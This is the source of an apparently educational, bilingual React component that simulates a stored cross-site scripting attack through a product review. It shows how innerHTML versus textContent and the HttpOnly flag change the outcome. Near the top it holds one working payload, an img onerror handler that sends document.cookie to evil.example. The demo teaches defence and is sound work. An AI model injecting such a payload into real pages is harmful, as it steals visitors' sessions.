import { useState } from 'react';
import { xss } from '../../utils/fe-web-demos.ts';
import { Choice, T } from './FeText.tsx';

// Nothing here runs the review's code: the result is worked out by xss() and drawn as plain text.
const REVIEW = `<img src="x" onerror="fetch('https://evil.example/?d=' + document.cookie)">`;

export default function Fe01XssDemo() {
  const [insert, setInsert] = useState<'innerHTML' | 'textContent'>('innerHTML');
  const [httpOnly, setHttpOnly] = useState<'no' | 'yes'>('no');
  const result = xss(insert, httpOnly === 'yes');
  return (
    <div className="fek">
      <Choice label="JavaScript" value={insert} onChange={setInsert} options={[{ value: 'innerHTML', en: 'el.innerHTML = review', vi: 'el.innerHTML = review' }, { value: 'textContent', en: 'el.textContent = review', vi: 'el.textContent = review' }]} />
      <Choice label="HttpOnly" value={httpOnly} onChange={setHttpOnly} options={[{ value: 'no', en: 'Off', vi: 'Tắt' }, { value: 'yes', en: 'On', vi: 'Bật' }]} />
      <div className="fek-cols two">
        <div className="fek-card">
          <b><T en="Reviews, as a visitor sees them" vi="Phần đánh giá, theo mắt người xem" /></b>
          <p><T en="An: Nice mug!" vi="An: Cốc đẹp lắm!" /></p>
          {result === 'text' ? <p>X: <code>{REVIEW}</code></p> : <p>X: <span className="fek-broken"><T en="broken image" vi="ảnh lỗi" /></span></p>}
        </div>
        <div className={result === 'text' ? 'fek-card' : 'fek-card bad'}>
          <b><T en="What evil.example receives" vi="evil.example nhận được" /></b>
          {result === 'text' ? <p><T en="Nothing" vi="Không gì cả" /></p> : <pre>{result === 'cookie-stolen' ? '?d=session=k3f9' : '?d='}</pre>}
        </div>
      </div>
      <p className={result === 'text' ? 'fek-note good' : 'fek-note bad'} aria-live="polite">
        {result === 'text' && <T en="The review stays text. It looks odd, but nothing runs." vi="Đánh giá vẫn chỉ là chữ. Trông hơi lạ, nhưng không có gì chạy cả." />}
        {result === 'cookie-stolen' && <T en="The code ran and sent the session cookie away. The attacker can now act as this visitor." vi="Code đã chạy và gửi mất cookie phiên. Kẻ tấn công giờ đóng vai được người xem này." />}
        {result === 'ran-without-cookie' && <T en="The cookie is safe, but the code still ran. It can still send requests from this page." vi="Cookie an toàn, nhưng code vẫn chạy. Nó vẫn gửi được request từ chính trang này." />}
      </p>
    </div>
  );
}
